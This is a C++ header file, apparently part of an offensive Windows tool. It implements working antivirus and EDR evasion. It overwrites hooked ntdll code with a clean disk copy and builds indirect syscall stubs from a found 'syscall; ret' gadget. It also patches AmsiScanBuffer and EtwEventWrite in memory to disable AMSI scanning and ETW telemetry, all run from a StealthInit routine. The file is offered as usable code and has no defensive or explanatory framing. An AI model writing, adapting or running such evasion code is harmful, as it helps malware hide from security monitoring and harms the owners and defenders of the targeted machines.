#pragma once
// Layer 1/2/3: ntdll .text restore, indirect syscalls, AMSI/ETW suppression.
// Included from main.cpp after compat.h. Self-contained.
#include <windows.h>
#include <winternl.h>
#include <vector>
#include <string>
#include <cstring>

static PVOID g_sys_gadget = nullptr;

// --- layer 1: overwrite hooked bytes in the mapped ntdll from the on-disk copy ---
static bool RestoreNtdll() {
    wchar_t p[MAX_PATH];
    if (!GetSystemDirectoryW(p, MAX_PATH)) return false;
    wcscat_s(p, MAX_PATH, L"\\ntdll.dll");

    HANDLE f = CreateFileW(p, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return false;
    DWORD sz = GetFileSize(f, nullptr);
    if (!sz || sz > 0x4000000) { CloseHandle(f); return false; }
    std::vector<BYTE> raw(sz);
    DWORD rd = 0;
    BOOL ok = ReadFile(f, raw.data(), sz, &rd, nullptr);
    CloseHandle(f);
    if (!ok || rd != sz) return false;

    auto* dos = (PIMAGE_DOS_HEADER)raw.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* nt = (PIMAGE_NT_HEADERS)(raw.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    HMODULE cur = GetModuleHandleW(L"ntdll.dll");
    if (!cur) return false;
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!(sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        if (!sec->SizeOfRawData || !sec->PointerToRawData) continue;
        if ((size_t)sec->PointerToRawData + sec->SizeOfRawData > raw.size()) continue;
        BYTE* dst = (BYTE*)cur + sec->VirtualAddress;
        DWORD old = 0;
        if (!VirtualProtect(dst, sec->SizeOfRawData, PAGE_EXECUTE_READWRITE, &old)) continue;
        memcpy(dst, raw.data() + sec->PointerToRawData, sec->SizeOfRawData);
        VirtualProtect(dst, sec->SizeOfRawData, old, &old);
    }
    return true;
}

// --- layer 2: locate a `syscall; ret` inside ntdll .text ---
static bool InitGadget() {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return false;
    auto* dos = (PIMAGE_DOS_HEADER)n;
    auto* nt = (PIMAGE_NT_HEADERS)((PBYTE)n + dos->e_lfanew);
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!(sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE* s = (BYTE*)n + sec->VirtualAddress;
        for (DWORD j = 0; j + 2 < sec->Misc.VirtualSize; j++)
            if (s[j] == 0x0F && s[j + 1] == 0x05 && s[j + 2] == 0xC3) {
                g_sys_gadget = s + j;
                return true;
            }
    }
    return false;
}

// --- syscall number out of a clean stub (4C 8B D1 B8 <ssn>) ---
static DWORD Ssn(const char* name) {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return 0;
    BYTE* p = (BYTE*)GetProcAddress(n, name);
    if (!p) return 0;
    if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8)
        return *(DWORD*)(p + 4);
    for (int i = 0; i < 24; i++)
        if (p[i] == 0xB8 && p[i + 5] == 0x00 && p[i + 6] == 0x00)
            return *(DWORD*)(p + i + 1);
    return 0;
}

// --- runtime-built indirect syscall stub: mov r10,rcx; mov eax,ssn; jmp [rip] ---
static void* SysStub(const char* name) {
    if (!g_sys_gadget) return nullptr;
    DWORD s = Ssn(name);
    if (!s) return nullptr;
    BYTE* m = (BYTE*)VirtualAlloc(nullptr, 32, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!m) return nullptr;
    const BYTE code[] = { 0x4C,0x8B,0xD1, 0xB8,0,0,0,0, 0xFF,0x25,0,0,0,0,0, 0,0,0,0,0,0,0,0 };
    memcpy(m, code, sizeof(code));
    *(DWORD*)(m + 4) = s;
    *(ULONGLONG*)(m + 14) = (ULONGLONG)g_sys_gadget;
    return m;
}

// --- layer 4: telemetry suppression ---
static bool PatchAmsi() {
    HMODULE a = GetModuleHandleW(L"amsi.dll");
    if (!a) a = LoadLibraryW(L"amsi.dll");
    if (!a) return false;
    BYTE* f = (BYTE*)GetProcAddress(a, "AmsiScanBuffer");
    if (!f) return false;
    DWORD old = 0;
    if (!VirtualProtect(f, 16, PAGE_EXECUTE_READWRITE, &old)) return false;
    const BYTE c[] = { 0xB8,0x57,0x00,0x07,0x80, 0xC3 };   // mov eax,E_INVALIDARG ; ret
    memcpy(f, c, sizeof(c));
    VirtualProtect(f, 16, old, &old);
    return true;
}

static bool PatchEtw() {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return false;
    BYTE* f = (BYTE*)GetProcAddress(n, "EtwEventWrite");
    if (!f) return false;
    DWORD old = 0;
    if (!VirtualProtect(f, 16, PAGE_EXECUTE_READWRITE, &old)) return false;
    const BYTE c[] = { 0x33,0xC0, 0xC2,0x14,0x00 };        // xor eax,eax ; ret 0x14
    memcpy(f, c, sizeof(c));
    VirtualProtect(f, 16, old, &old);
    return true;
}

static void StealthInit() {
    RestoreNtdll();
    InitGadget();
    PatchEtw();
    PatchAmsi();
}

